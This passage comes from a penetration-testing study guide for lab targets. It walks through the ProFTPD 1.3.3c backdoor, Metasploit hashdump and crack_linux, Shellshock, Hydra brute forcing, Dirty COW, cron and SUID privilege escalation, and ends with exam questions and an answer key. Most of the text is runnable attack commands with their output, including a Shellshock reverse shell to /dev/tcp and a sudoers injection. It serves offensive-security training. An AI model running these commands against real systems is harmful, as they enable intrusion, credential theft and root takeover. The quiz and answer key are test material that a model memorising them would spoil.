- `no-user` means Meterpreter could not resolve a username, which is
  normal when the account has no name entry. The UID is what matters.

**Hands-on: finding and running the hashdump module.**

```bash
search hashdump
```

```text
 Id  Name                                            Rank    Description
 --  ----                                            ----    -----------
 11  post/osx/gather/hashdump                        normal  OS X
 12  post/solaris/gather/hashdump                    normal  Solaris
 13  post/windows/gather/credentials/domain_hashdump normal  Domain
 14  post/windows/gather/credentials/mcafee_vse...   normal  McAfee
 15  post/windows/gather/credentials/mssql_local...  normal  MSSQL
 16  post/windows/gather/hashdump                    normal  Windows
 17  post/windows/gather/smart_hashdump              normal  Windows
```

The table is cut at the left edge in the screenshot, and the descriptions
are shortened here for width. The row you want is not in this visible
slice. It is `post/linux/gather/hashdump`, which you select directly:

```bash
use post/linux/gather/hashdump
show options
set SESSION 2
run
```

```text
Module options (post/linux/gather/hashdump):

   Name     Current Setting  Required  Description
   ----     ---------------  --------  -----------
   SESSION                   yes       The session to run this module on.

SESSION => 2
```

```text
[+] root:$6$sgewtGbw$ihhoUYASuXTh7Dmw0adpC7a3fBGkf9hkOQCfFBQRMIF8/0w6g/
Mh4jMWJ0yEFiZyqVQhZ4.vuS8XOyq.hLQBb.:0:0:root:/root:/bin/bash
[+] Unshadowed Password File:
    /root/.msf4/loot/20220103012145_default_192.44.156.3_
    linux.hashes_904582.txt
[*] Post module execution completed
```

The hash is one long line in the original. It is wrapped here for width.

Part by part:

- `use post/linux/gather/hashdump` selects the module. The `post/` prefix
  means it runs against an existing session, not a remote port.
- `SESSION` is the only option. It must be a Meterpreter session.
- `set SESSION 2` points it at the Meterpreter session.
- `run` executes it. `exploit` also works for post modules.
- `[+] root:$6$...` is the shadow line, already combined with the passwd
  fields so it is ready to crack.
- `Unshadowed Password File` is where Metasploit saved the loot on your
  machine. That path is what you feed to John.

How to read the hash:

- `$6$` is SHA-512 crypt.
- `sgewtGbw` is the salt.
- The rest is the hash.
- `0:0:root:/root:/bin/bash` is the passwd data appended to the shadow
  data. That is what "unshadowed" means.

**Useful variations:**

- Run the module from inside the Meterpreter session:
  `run post/linux/gather/hashdump`
- Read the loot file directly:
  `cat /root/.msf4/loot/<file>.txt`
- If the target has no Meterpreter build for its architecture, use the
  shell and `cat /etc/shadow` directly. You are root, so it works.

**Common mistakes and fixes:**

- Running the module on the shell session. Fix: use the Meterpreter
  session ID. The module warns and may still work, as block 3.23 shows,
  but the supported path is Meterpreter.
- Looking for the hash in the terminal only. Fix: the loot file is the
  reliable copy. Note the path.
- Forgetting that the hash is one line. Fix: copy the whole line,
  including the `root:` prefix and the trailing passwd fields.

**Worked example.** You have session 1, a command shell. You run
`sessions -u 1` and get session 2, Meterpreter, as root. You run
`use post/linux/gather/hashdump`, `set SESSION 2`, `run`, and get the root
SHA-512 hash plus a loot file path. You copy the hash to `hash.txt` on
Kali and crack it in block 3.23.

**Lab question angle:** "What is the root password hash?" You report the
full `$6$...` string. "Where did Metasploit save the unshadowed file?" You
report the loot path. "Why upgrade the shell?" You explain that post
modules need Meterpreter features.

**Why it works and how defenders stop it:** root can read `/etc/shadow`,
and Meterpreter gives you a clean way to run that read and collect the
output. Defenders protect root, monitor for Meterpreter stagers in `/tmp`,
and rotate passwords after compromise.

**Memory aid:** Shell runs commands. Meterpreter runs modules.

### 3.22 ProFTPD: Confirm with the vuln Script and Re-Exploit

**In one line:** the `vuln` script category confirms the backdoor by
running `id` through it, and a clean Metasploit run gives you a background
session in one line.

**Theory in simple words.** Nmap has a script category called `vuln`. It
runs every script tagged as a vulnerability check against the ports you
select. For FTP it includes `ftp-proftpd-backdoor`, which sends the
trigger, connects to the shell, runs `id`, and prints the result. That is
stronger evidence than a version match, because it proves the backdoor
actually responds.

The notes show this on page 25, after the first exploitation. It is a
useful habit: confirm with a scanner, then exploit with a tool, and keep
both outputs for the report.

Analogy: the version banner is a name on a door. The vuln script knocks
and someone answers.

**How it works:**

1. Nmap connects to port 21.
2. The script sends `HELP ACIDBITCHEZ`.
3. The daemon opens a shell on port 6200.
4. The script connects to 6200 and runs `id`.
5. It prints the command and its output under the script name.

**Hands-on: the confirmation.**

```bash
nmap --script vuln -p 21 demo.ine.local
```

```text
PORT   STATE SERVICE
21/tcp open  ftp

| ftp-proftpd-backdoor:
|   This installation has been backdoored.
|   Command: id
|_  Results: uid=0(root) gid=0(root) groups=0(root),65534(nogroup)
MAC Address: 02:42:C0:46:72:03 (Unknown)
```

Part by part:

- `--script vuln` runs the whole vulnerability category.
- `-p 21` limits the scan to the FTP port, which keeps it fast.
- `demo.ine.local` is the target hostname.
- `ftp-proftpd-backdoor` is the script that matched.
- `Command: id` is what the script ran through the backdoor.
- `Results: uid=0(root)` is the proof. The backdoor runs as root.

**Hands-on: the clean exploit run.**

The notes then show the same attack as a short command list:

```bash
msfconsole -q
use exploit/unix/ftp/proftpd_133c_backdoor
set payload payload/cmd/unix/reverse
set RHOSTS demo.ine.local
set LHOST 192.70.114.2
exploit -z
```

```text
payload => cmd/unix/reverse
RHOSTS => demo.ine.local
LHOST => 192.70.114.2
[*] Started reverse TCP double handler on 192.70.114.2:4444
[*] 192.70.114.3:21 - Sending Backdoor Command
[*] Accepted the first client connection...
[*] Accepted the second client connection
[*] Command: echo 7UJq2uIzCtAPFRDQ;
[*] Writing to socket A
[*] Writing to socket B
[*] Reading from sockets...
[*] Reading from socket A
[*] A: "7UJq2uIzCtAPFRDQ\r\n"
[*] Matching...
[*] B is input...
[*] Command shell session 1 opened
    (192.70.114.2:4444 -> 192.70.114.3:55328) at 2024-07-10 08:41:02
[*] Session 1 created in the background.
```

Part by part:

- `set payload payload/cmd/unix/reverse` chooses a reverse shell payload.
  The `payload/` prefix is optional in recent Metasploit versions.
- `set LHOST 192.70.114.2` is your Kali address. The target connects back
  to it, so it must be reachable from the target.
- `exploit -z` runs the exploit and does not switch into the new session.
  `-z` means background it. You stay at the module prompt.
- `Session 1 created in the background` confirms `-z` worked.

Why use `-z`: you often want to run a post module immediately, and staying
at the prompt saves a step. It also keeps the session from taking over
your console while you set up the next command.

**Useful variations:**

- Run the exploit and enter the session: drop `-z`.
- Check the session list after `-z`: `sessions -l`.
- Interact with it: `sessions -i 1`.
- Use `check` before `exploit` if the module supports it. This one does
  not have a check method, so the vuln script is your check.

**Common mistakes and fixes:**

- Setting `LHOST` to a NAT address the target cannot reach. Fix: use the
  address on the interface that faces the target, usually `tun0` or
  `eth1`.
- Forgetting `-z` and wondering why the prompt changed. Fix: you are in
  the session. Type `background` or press Ctrl+Z.
- Running the vuln script against all ports. Fix: use `-p 21`. The full
  category is slow.
- Treating the script output as proof of exploitability on every host.
  Fix: it is proof on this host, at this moment. Note the date.

**Worked example.** You scan `10.10.10.5` with `--script vuln -p 21` and
see `uid=0(root)` in the results. You start `msfconsole -q`, select the
module, set `RHOSTS`, `LHOST`, and run `exploit -z`. You get session 1 in
the background. You run `sessions -i 1`, then `id`, and confirm root.

**Lab question angle:** "Prove the FTP service is backdoored." You show
the vuln script output with `uid=0(root)`. "What payload type does the
module use?" You answer `cmd/unix`. "What does `-z` do?" You answer that
it backgrounds the session.

**Why it works and how defenders stop it:** the backdoor is in the binary,
so it answers any client that knows the trigger. Defenders verify
software provenance and upgrade.

**Memory aid:** vuln script proves it, Metasploit owns it, `-z` keeps your
prompt.

### 3.23 Hashdump and Cracking with crack_linux

**In one line:** dump the shadow hashes from the session, then let the
`crack_linux` auxiliary module run John the Ripper on them and print the
plaintext.

**Theory in simple words.** Metasploit ships an auxiliary module that
wraps John the Ripper. An auxiliary module does not need a session. It
works on files and data you already collected. `crack_linux` takes the
hashes from the loot directory, writes them to a temporary file, picks the
right John format, runs John with a wordlist and rules, and prints a table
of cracked passwords.

The notes show two steps. First the hashdump, then the crack. The second
step is where the plaintext appears.

Analogy: hashdump is copying the safe's combination onto paper. Cracking
is trying combinations until the lock opens.

**How it works:**

1. The hashdump module writes the unshadowed hashes to a loot file.
2. `crack_linux` reads that loot.
3. It checks which hash types are present: md5crypt, descrypt, bsdicrypt,
   sha512crypt.
4. You enable the type you have with a `set` option, here `SHA512 true`.
5. It writes a temporary wordlist and runs John with `--format=sha512crypt`
   and `--rules=single`.
6. John prints progress and the cracked password.
7. The module prints a table with username, hash type, password, and
   method.

**Hands-on: the hashdump on the new session.**

```bash
use post/linux/gather/hashdump
set SESSION 1
exploit
```

```text
[!] SESSION may not be compatible with this module
[!]  * incompatible session platform: unix. This module works with: Linux.
[+] root:$6$sgewtGbw$ihhoUYASuXTh7Dmw0adpC7a3fBGkf9hkOQCfFBQRMIF8/0w6g/
Mh4jMWJ0yEFiZyqVQhZ4.vuS8XOyq.hLQBb.:0:0:root:/root:/bin/bash
[+] Unshadowed Password File:
    /root/.msf4/loot/20240710084143_default_192.70.114.3_
    linux.hashes_648201.txt
[+] Post module execution completed
```

How to read it:

- `[!] SESSION may not be compatible` is a warning, not a stop. The
  session platform is reported as `unix`, and the module is written for
  `Linux`. The module still ran because the commands it uses are plain
  shell commands that work on any Unix.
- The `[+]` lines are the results. The hash is the same one as before,
  which confirms the target is the same image.
- The loot path has a new timestamp. Each run creates a new file.

> **TRAP:** do not stop at the warning. Read the `[+]` lines. If the hash
> is there, the module worked. If the warning is followed by no `[+]`
> lines, then the session really is incompatible and you should use the
> Meterpreter session instead.

**Hands-on: cracking.**

```bash
use auxiliary/analyze/crack_linux
set SHA512 true
run
```

```text
SHA512 => true
[*] No md5crypt found to crack
[*] No descrypt found to crack
[*] No bsdicrypt found to crack
Created directory: /root/.john
[+] john Version Detected: 1.9.0-jumbo-1+bleeding-aec1328d6c
[+] Wordlist file written out to /tmp/jtrtmp20240710-1176-ke8n2j
[*] Checking sha512crypt hashes already cracked...
[*] Cracking sha512crypt hashes in single mode
[*] Cracking Command: /usr/sbin/john --session=YSQSjemh --no-log
    --config=/usr/share/metasploit-framework/data/jtr/john.conf
    --pot=/root/.msf4/john.pot --format=sha512crypt
    --wordlist=/tmp/jtrtmp20240710-1176-ke8n2j --rules=single
    /tmp/hashes_sha512crypt_20240710-1176-poxhnp

Using default input encoding: UTF-8
Will run 16 OpenMP threads
1g 0:00:00:01 DONE (2024-07-10 08:42) 0.6993g/s 1432p/s 1432c/s
Use the "show" option to display all of the cracked passwords reliably
Session completed.

[+] Cracked Hashes

DB ID  Hash Type     Username  Cracked Password  Method
-----  ---------     --------  ----------------  ------
1      sha512crypt   root      password          Single

[*] Auxiliary module execution completed
```

Part by part:

- `use auxiliary/analyze/crack_linux` selects the cracking module.
- `set SHA512 true` tells it to crack SHA-512 crypt hashes. The option is
  off by default, so without it the module skips your hash.
- `run` starts the process. `exploit` also works.
- `No md5crypt found` and the other "No" lines mean those hash types were
  not present. They are informational.
- `john Version Detected` confirms John is installed and reachable.
- `Wordlist file written out` is the temporary list Metasploit generated.
  It is built from the module's built-in wordlist plus rules.
- `Cracking Command` is the exact John command line. It is long, so it is
  wrapped here for width. Read it to learn the flags: `--format`,
  `--wordlist`, `--rules=single`, `--pot`.
- `Will run 16 OpenMP threads` is John using all cores.
- `1g 0:00:00:01 DONE` means one guess finished in one second. The hash
  was weak enough to fall immediately.
- `Cracked Hashes` is the result table. `root` / `password` / `Single`
  means the password was found in single-word mode.

How to read the result table:

- `DB ID` is Metasploit's internal record number.
- `Hash Type` is `sha512crypt`, matching the `$6$` prefix.
- `Username` is `root`.
- `Cracked Password` is the plaintext. Here it is literally `password`.
- `Method` is `Single`, which means John's single-word mode, not the full
  wordlist. The password was so common it did not need the list.

**Useful variations:**

- Crack MD5 crypt instead: `set MD5 true`.
- Crack several types at once: set each option to true.
- Use your own wordlist: check `show options` for the wordlist path
  option, which varies by Metasploit version.
- Crack outside Metasploit with John directly:
  `john --format=sha512crypt`
  `--wordlist=/usr/share/wordlists/rockyou.txt hash.txt`
- Show results later: `john --show --format=sha512crypt hash.txt`.

**Common mistakes and fixes:**

- Forgetting `set SHA512 true`. Fix: the module prints "No sha512crypt
  found" or skips the hash. Set the type that matches the `$` prefix.
- Running `crack_linux` before the hashdump. Fix: there is nothing to
  crack. Run the hashdump first.
- Expecting a strong password to crack. Fix: if the table is empty, the
  password is not in the wordlist. Move on.
- Confusing the loot file with the hash. Fix: the loot file holds the
  unshadowed line. The hash is the `$6$...` part.

**Worked example.** You have a root shell on `10.10.10.5` from the ProFTPD
backdoor. You dump the hash, run `crack_linux` with `SHA512 true`, and get
`root:password`. You now have a plaintext credential. You try it against
SSH on the same host and against other hosts in the subnet. Reuse is
common, and one cracked password often opens three machines.

**Lab question angle:** "What is the plaintext root password?" You answer
from the `Cracked Hashes` table. "Which module cracked it?" You answer
`auxiliary/analyze/crack_linux`. "Why set `SHA512 true`?" You explain that
the option enables that hash type, and the `$6$` prefix identifies it.

**Why it works and how defenders stop it:** the hash is offline-checkable
and the password is common. Defenders use long unique passwords, a slow
hash such as yescrypt or Argon2, and rotate credentials after any
suspected compromise.

**Memory aid:** Dump, set the type, run, read the table.

## 4. Chained Scenarios

Three mini-engagements that use this module end to end. Commands are
shown in order with a one-line reason. Full explanations are in the block
named in brackets.

### Scenario A: Web Server to Shell with Shellshock

**Goal:** get command execution on `192.24.241.3` and read a protected
file.

```bash
nmap -sV -p 80 192.24.241.3
```

Apache 2.4.6 on port 80. Old enough to be interesting. (see 3.1)

```bash
curl -s http://192.24.241.3/ | grep -i cgi
```

The page source calls `/gettime.cgi`. That is the CGI vector. (see 3.3)

```bash
nmap -sV 192.24.241.3 --script=http-shellshock \
  --script-args "http-shellshock.uri=/gettime.cgi"
```

The script reports VULNERABLE with CVE-2014-6271. Confirmed, not guessed.
(see 3.4)

```bash
curl -s http://192.24.241.3/gettime.cgi \
  -H "User-Agent: () { :; }; echo; echo; /bin/bash -c 'id'"
```

The body returns `uid=33(www-data)`. Command execution works. (see 3.5)

```bash
nc -lvnp 4444
```

Listener ready on Kali.

```bash
curl -s http://192.24.241.3/gettime.cgi \
  -H "User-Agent: () { :; }; /bin/bash -c \
  'bash -i >& /dev/tcp/10.10.14.2/4444 0>&1'"
```

A shell connects back as `www-data`. (see 3.5)

```bash
cat /etc/passwd
ls -al /var/www
```

You collect usernames and look for config files with database
credentials. Those credentials are the next move, either to SSH or to the
web application's database.

**What I write down:** target IP, Apache version, CGI path, CVE, the user
I landed as, and every username from `/etc/passwd` that has a real shell.

### Scenario B: FTP Brute Force to SMB Shares to Flag

**Goal:** get the flag from the `admin` share on `192.56.47.3`.

```bash
nmap -sV -p 21,22,445 192.93.66.3 192.56.47.3
```

Two hosts, three services. FTP on the first, SMB on the second. (see 3.1)

```bash
hydra -L /usr/share/metasploit-framework/data/wordlists/common_users.txt \
  -P /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt \
  192.93.66.3 -t 4 ftp
```

Seven FTP hits, including `sysadmin:654321` and `admin`-style accounts.
(see 3.6)

```bash
hydra -l admin \
  -P /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt \
  192.56.47.3 smb
```

Password reuse fails or is not tried, so you brute force SMB directly and
get `admin:password1`. (see 3.8)

```bash
smbmap -H 192.56.47.3 -u admin -p password1
```

Three shares: `shawn`, `nancy`, `admin`. The `admin` share is READ, WRITE.
(see 3.9)

```bash
smbclient //192.56.47.3/admin -U admin
```

```text
smb: \> dir
smb: \> cd hidden\
smb: \hidden\> dir
smb: \hidden\> get flag.tar.gz
smb: \hidden\> exit
```

The `hidden` folder holds `flag.tar.gz`. (see 3.10)

```bash
tar xzf flag.tar.gz
cat flag
```

```text
2727069bc058053bd561ce372721c92e
```

Flag captured. (see 3.10)

```bash
enum4linux -a 192.56.47.3
```

Four users and four groups. Those usernames feed the next Hydra run
against SSH. (see 3.11)

**What I write down:** both IPs, the FTP hits, the SMB hit, the share
list with permissions, the flag, and the user list from enum4linux.

### Scenario C: ProFTPD Backdoor to Root Hash to Plaintext

**Goal:** get root on `192.44.156.3` and recover the root password.

```bash
nmap -sV 192.44.156.3
```

`ProFTPD 1.3.3c` on port 21. That version is the backdoored one. (see 3.20)

```bash
nmap --script vuln -p 21 192.44.156.3
```

`ftp-proftpd-backdoor` returns `uid=0(root)`. Confirmed. (see 3.22)

```bash
msfconsole -q
```

```text
use exploit/unix/ftp/proftpd_133c_backdoor
set payload payload/cmd/unix/reverse
set RHOSTS 192.44.156.3
set LHOST 10.10.14.2
exploit -z
```

A command shell session opens in the background. (see 3.20, 3.22)

```text
sessions -i 1
id
```

`uid=0(root)`. No privilege escalation needed. The backdoor already runs
as root. (see 3.20)

```text
sessions -u 1
```

Session 2 is Meterpreter. Post modules need it. (see 3.21)

```text
use post/linux/gather/hashdump
set SESSION 2
run
```

The root SHA-512 hash and a loot file path. (see 3.21)

```text
use auxiliary/analyze/crack_linux
set SHA512 true
run
```

```text
DB ID  Hash Type     Username  Cracked Password  Method
-----  ---------     --------  ----------------  ------
1      sha512crypt   root      password          Single
```

Plaintext root password recovered. (see 3.23)

```bash
ssh root@192.44.156.3
```

If SSH is open, the cracked password gives a stable login that survives a
reboot, unlike the backdoor session.

**Fallback if the backdoor is patched.** You still have a shell as a
normal user, so run the local chain: `uname -a`, then the suggester (see
3.13), then Dirty COW (see 3.14). If the kernel is patched, check cron
(see 3.16) and SUID (see 3.18). One of the three usually works on a
training image.

**What I write down:** the version, the CVE or backdoor name, the session
type, the full hash, the cracked password, and the loot file path.

## 5. Decision Guide and Exam Strategy

### If I see X, I try Y

| Signal | First action | Block |
|--------|--------------|-------|
| Port 80, Apache, `.cgi` in source | http-shellshock script | 3.4 |
| Port 21, FTP, no version clue | Hydra with common lists | 3.6 |
| Port 22, SSH, password prompt | Hydra, low `-t` | 3.7 |
| Port 445, SMB/Samba | smbclient -L -N, then Hydra | 3.8 |
| Valid SMB credentials | smbmap, then smbclient | 3.9 |
| Need usernames for a brute force | enum4linux -a | 3.11 |
| Shell as www-data, old kernel | uname -a, suggester | 3.13 |
| Kernel 3.2 or older Ubuntu | Dirty COW 40839 | 3.14 |
| Root cron job, writable script | Replace script, wait | 3.16 |
| SUID binary calling a bare name | Replace the called file | 3.18 |
| Root shell, need passwords | cat /etc/shadow, crack | 3.19 |
| Port 21, ProFTPD 1.3.3c | Metasploit backdoor module | 3.20 |
| Command shell, need post modules | sessions -u | 3.21 |
| Hash starts with `$6$` | crack_linux, SHA512 true | 3.23 |

### Enumeration checklist for this module

1. Full TCP scan with versions: `nmap -sV -p- target`.
2. Note every port, service, and version. Version numbers are search keys.
3. For each web port, fetch the page and read the source for `.cgi`,
   `.sh`, `.pl`, and form actions.
4. For FTP, try anonymous before brute force.
5. For SSH, check whether password authentication is offered.
6. For SMB, try a null session before brute force.
7. With any credential, run enum4linux and smbmap.
8. With any shell, run `id`, `uname -a`, `cat /etc/passwd`, and
   `sudo -l`.
9. Look for cron jobs in `/etc/crontab`, `/etc/cron.d/`, and
   `/var/spool/cron/crontabs/`.
10. Look for SUID files with `find / -perm -4000 -type f 2>/dev/null`.
11. Read `/etc/shadow` as soon as you are root.
12. Write every finding down before you move to the next host.

### Common traps

- **Trap: treating a version as a vulnerability.** A banner is a lead, not
  proof. Confirm with a script or a manual test.
- **Trap: brute forcing before trying anonymous or null sessions.** One
  command can save an hour.
- **Trap: `-l` versus `-L` in Hydra.** Lowercase is one value, uppercase
  is a file. Getting this wrong wastes a run.
- **Trap: high `-t` on SSH or SMB.** SSH rate-limits, SMB serialises.
  Keep `-t` at 4 or lower.
- **Trap: reading a `.gz` file as text.** Extract it first.
- **Trap: running a kernel exploit on the wrong kernel.** Check the tags
  in the suggester output. A wrong exploit can crash the host.
- **Trap: overwriting `/etc/sudoers`.** Always append with `>>`.
- **Trap: expecting `gid=0` after a SUID exploit.** SUID changes the user
  only.
- **Trap: stopping at the hashdump warning.** Read the `[+]` lines. The
  module often works anyway.
- **Trap: forgetting to restore a modified script.** Put the original back
  so the host stays usable for later tasks.

### Note-taking in the lab

| What | Example | Where to record |
|------|---------|-----------------|
| Host and ports | 10.10.10.5: 21, 22, 80 | Host table |
| Service versions | ProFTPD 1.3.3c | Host table |
| Credentials | admin:password1 | Credential table |
| Hashes | root:$6$... | Credential table |
| Flags | 32 hex chars | Flag table |
| Paths | /usr/local/share/copy.sh | Notes per host |

Keep one row per host and one row per credential. When a question asks
for a value, you want to search a table, not scroll a terminal.

### Turning findings into answers

**Multiple choice.** The question usually describes a symptom and asks
for the cause or the tool. Match the symptom to the block: a `.cgi` path
means Shellshock, a `777` script means cron, a SUID binary with `system`
means path hijack.

**Dynamic value.** The answer is a value you found: a flag, a hash, a
password, a version. Copy it exactly. Do not retype a 32-character hex
string from memory.

**Fill in the blank.** The answer is usually a single word or number: a
port, a CVE, a username, a permission mode. Read the question for the
expected format. If it asks for a port, answer `445`, not `SMB`.

## 6. Practice

Eighteen lab-style tasks, then ten exam-style questions. Answers and
explanations follow all of them.

### Lab tasks

Eighteen tasks. Each one gives a scenario, the action, the command, the
output to expect, and how to turn it into an answer.

**Task 1. Service inventory.**

Scenario: you are given `10.10.10.5` with no other information.

Do: run a version scan of the common ports.

Command: `nmap -sV -p 21,22,80,139,445 10.10.10.5`

Expect: a list of open ports with banners.

Answer: record each port, service, and version in your host table.

**Task 2. Find the CGI script.**

Scenario: port 80 runs Apache and the page shows a live clock.

Do: read the source and find the script that feeds the clock.

Command: `curl -s http://10.10.10.5/ | grep -i cgi`

Expect: a line with `xhttp.open("GET", "/gettime.cgi", true);`.

Answer: the path is `/gettime.cgi`.

**Task 3. Confirm Shellshock.**

Scenario: you have the CGI path from task 2.

Do: run the Nmap script against that path.

Command:

```bash
nmap -sV 10.10.10.5 --script=http-shellshock \
  --script-args "http-shellshock.uri=/gettime.cgi"
```

Expect: `State: VULNERABLE (Exploitable)` and CVE-2014-6271.

Answer: the host is vulnerable to CVE-2014-6271.

**Task 4. Read a file through Shellshock.**

Scenario: the host is confirmed vulnerable.

Do: send a header that runs `id`.

Command:

```bash
curl -s http://10.10.10.5/gettime.cgi \
  -H "User-Agent: () { :; }; echo; echo; /bin/bash -c 'id'"
```

Expect: `uid=33(www-data)` in the body.

Answer: the web server runs as `www-data`.

**Task 5. FTP brute force.**

Scenario: port 21 is open and anonymous login fails.

Do: run Hydra with the Metasploit common lists.

Command:

```bash
hydra -L /usr/share/metasploit-framework/data/wordlists/common_users.txt \
  -P /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt \
  10.10.10.5 -t 4 ftp
```

Expect: one or more `[21][ftp]` hit lines.

Answer: record each `login:` and `password:` pair.

**Task 6. SSH brute force.**

Scenario: port 22 is open and asks for a password.

Do: run Hydra with a short password list and low thread count.

Command:

```bash
hydra -L /usr/share/metasploit-framework/data/wordlists/common_users.txt \
  -P /usr/share/metasploit-framework/data/wordlists/common_passwords.txt \
  10.10.10.5 -t 4 ssh
```

Expect: `[22][ssh]` hit lines.

Answer: record the pair and log in with `ssh user@10.10.10.5`.

**Task 7. SMB null session.**

Scenario: port 445 is open.

Do: try to list shares without credentials.

Command: `smbclient -L //10.10.10.5 -N`

Expect: either a share list or `NT_STATUS_ACCESS_DENIED`.

Answer: if shares appear, no brute force is needed for listing.

**Task 8. SMB brute force and share map.**

Scenario: the null session failed.

Do: brute force `admin`, then map the shares.

Command:

```bash
hydra -l admin \
  -P /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt \
  10.10.10.5 smb
```

Then: `smbmap -H 10.10.10.5 -u admin -p password1`

Expect: a permissions table.

Answer: name the share with `READ, WRITE`.

**Task 9. Pull the flag from a share.**

Scenario: the `admin` share is readable.

Do: connect, find the hidden folder, download the archive.

Command: `smbclient //10.10.10.5/admin -U admin`

Then: `dir`, `cd hidden\`, `dir`, `get flag.tar.gz`, `exit`.

Then: `tar xzf flag.tar.gz` and `cat flag`.

Expect: a 32-character hex string.

Answer: the flag value.

**Task 10. Enumerate users.**

Scenario: you have `admin:password1` on SMB.

Do: run full enumeration.

Command: `enum4linux -a 10.10.10.5`

Expect: `Unix User\` lines with names.

Answer: list every username. Use them for SSH and FTP.

**Task 11. Read the kernel.**

Scenario: you have a shell as `www-data`.

Do: get the kernel and architecture.

Command: `uname -a`

Expect: a line with the kernel release and `x86_64`.

Answer: record the exact release string.

**Task 12. Run the suggester.**

Scenario: the kernel is old.

Do: transfer and run linux-exploit-suggester.

Command: `./linux-exploit-suggester.sh`

Expect: CVE entries with exposure ratings and download URLs.

Answer: name the first entry marked `highly probable`.

**Task 13. Compile Dirty COW.**

Scenario: the suggester returned CVE-2016-5195 with exploit 40839.

Do: rename and compile.

Command: `mv 40839.c dirty.c`

Then: `gcc -pthread dirty.c -o dirty -lcrypt`

Expect: a `dirty` binary and no compiler errors.

Answer: explain what `-pthread` and `-lcrypt` add.

**Task 14. Run Dirty COW.**

Scenario: the binary is on the target in `/tmp`.

Do: run it and set a password.

Command: `./dirty`

Then: `ssh firefart@10.10.10.5`

Expect: a root prompt after login.

Answer: run `id` and report the UID.

**Task 15. Find a root cron job.**

Scenario: you are a normal user on the host.

Do: read the system crontab and the drop-in folder.

Command: `cat /etc/crontab`

Then: `ls -al /etc/cron.d/`

Expect: a line with `root` and a script path.

Answer: name the script and its schedule.

**Task 16. Abuse the cron script.**

Scenario: the script is mode `777`.

Do: replace it with a sudoers line, wait, and check.

Command:

```bash
printf '#!/bin/bash\necho "student ALL=NOPASSWD:ALL" >> /etc/sudoers' \
  > /usr/local/share/copy.sh
```

Then: wait one minute, then `sudo -l`.

Expect: `(root) NOPASSWD: ALL`.

Answer: run `sudo su` and read `/root/flag`.

**Task 17. Find and abuse SUID.**

Scenario: you are a normal user.

Do: find SUID files, inspect the interesting one, replace what it calls.

Command: `find / -perm -4000 -type f 2>/dev/null`

Then: `file welcome` and `strings welcome`.

Then: `rm greetings`, `cp /bin/bash greetings`, `./welcome`.

Expect: a root prompt.

Answer: explain why the group ID stays the same.

**Task 18. Dump and crack.**

Scenario: you are root through the ProFTPD backdoor.

Do: upgrade the shell, dump hashes, crack them.

Command: `sessions -u 1`

Then: `use post/linux/gather/hashdump`, `set SESSION 2`, `run`.

Then: `use auxiliary/analyze/crack_linux`, `set SHA512 true`, `run`.

Expect: a `Cracked Hashes` table.

Answer: report the plaintext password and the hash type.

### Exam-style questions

**Q1.** Which service uses TCP port 445 on a Linux host?

- A. Apache
- B. SSH
- C. Samba
- D. FTP

**Q2.** A web page source contains
`xhttp.open("GET", "/gettime.cgi", true);`. Which vulnerability should
you test first?

- A. SQL injection
- B. Shellshock
- C. Cross-site scripting
- D. Directory traversal

**Q3.** Fill in the blank: the Shellshock trigger string is `() { :; };`
and the CVE is CVE-______.

**Q4.** Which Hydra flag takes a file of usernames?

- A. `-l`
- B. `-L`
- C. `-p`
- D. `-P`

**Q5.** You run `smbmap -H 10.10.10.5 -u admin -p password1` and see
`backups READ, WRITE`. What can you do with that share?

- A. Only list it
- B. Read and upload files
- C. Execute commands as root
- D. Nothing, it is a decoy

**Q6.** Find the value: on `10.10.10.5`, the `admin` share contains a
`hidden` folder with `flag.tar.gz`. What is the flag?

**Q7.** A kernel is `3.2.0-23-generic` on Ubuntu 12.04. Which exploit does
linux-exploit-suggester mark as highly probable?

- A. CVE-2021-4034
- B. CVE-2016-5195
- C. CVE-2019-0708
- D. CVE-2014-6271

**Q8.** Fill in the blank: a root cron job runs a script with mode ______,
which lets any user replace it.

**Q9.** A SUID binary owned by root calls `greetings` without a full path.
What do you do?

- A. Read `/etc/shadow` directly
- B. Replace `greetings` with a copy of `/bin/bash`
- C. Change the binary's owner
- D. Run it with `sudo`

**Q10.** Find the value: the root hash on the target is
`$6$sgewtGbw$...`. Which hashing algorithm is it, and which `crack_linux`
option enables cracking it?

### Answer key

**A1. C.** Samba is the Linux implementation of SMB and listens on 445.
Apache is 80/443, SSH is 22, FTP is 21. (see 3.1, 3.8)

**A2. B.** A `.cgi` script executed by Apache is the delivery path for
Shellshock. The other three do not apply to this line. (see 3.2, 3.3)

**A3. CVE-2014-6271.** Disclosed 24 September 2014. It affects Bash, so it
applies to Linux and other Unix-like systems, not Windows. (see 3.2)

**A4. B.** Capital `-L` is a file of usernames. Lowercase `-l` is a single
username. The same rule applies to `-P` and `-p`. (see 3.6)

**A5. B.** `READ, WRITE` means you can list, download, and upload. It does
not mean command execution. (see 3.9)

**A6.** Connect with `smbclient //10.10.10.5/admin -U admin`, run `dir`,
`cd hidden\`, `get flag.tar.gz`, `exit`, then `tar xzf flag.tar.gz` and
`cat flag`. The value is the 32-character hex string in the file. (see
3.10)

**A7. B.** Dirty COW, CVE-2016-5195, lists Ubuntu 12.04 in its tags and is
marked highly probable. CVE-2021-4034 is PwnKit, CVE-2019-0708 is BlueKeep
on Windows, CVE-2014-6271 is Shellshock. (see 3.13)

**A8. 777.** World-writable. Any user can replace the contents, and root
runs them on the next schedule. (see 3.16)

**A9. B.** Replace the called program with a shell. The SUID binary runs
as root and calls the bare name, so your file runs as root. (see 3.18)

**A10.** `$6$` is SHA-512 crypt. The option is `set SHA512 true` in
`auxiliary/analyze/crack_linux`. (see 3.19, 3.23)

## 7. Recap Card and Flashcards

### Recap Card

One line per command, ready to copy. The number in brackets is the block
where it is fully explained.

```bash
nmap -sV 10.10.10.5                              # service versions [3.1]
curl -s http://10.10.10.5/ | grep -i cgi         # find CGI scripts [3.3]
nmap -sV 10.10.10.5 --script=http-shellshock \
  --script-args "http-shellshock.uri=/gettime.cgi"   # confirm [3.4]
curl -s http://10.10.10.5/gettime.cgi \
  -H "User-Agent: () { :; }; echo; echo; /bin/bash -c 'id'"  # RCE [3.5]
hydra -L users.txt -P pass.txt 10.10.10.5 -t 4 ftp    # FTP [3.6]
hydra -L users.txt -P pass.txt 10.10.10.5 -t 4 ssh    # SSH [3.7]
hydra -l admin -P pass.txt 10.10.10.5 smb             # SMB [3.8]
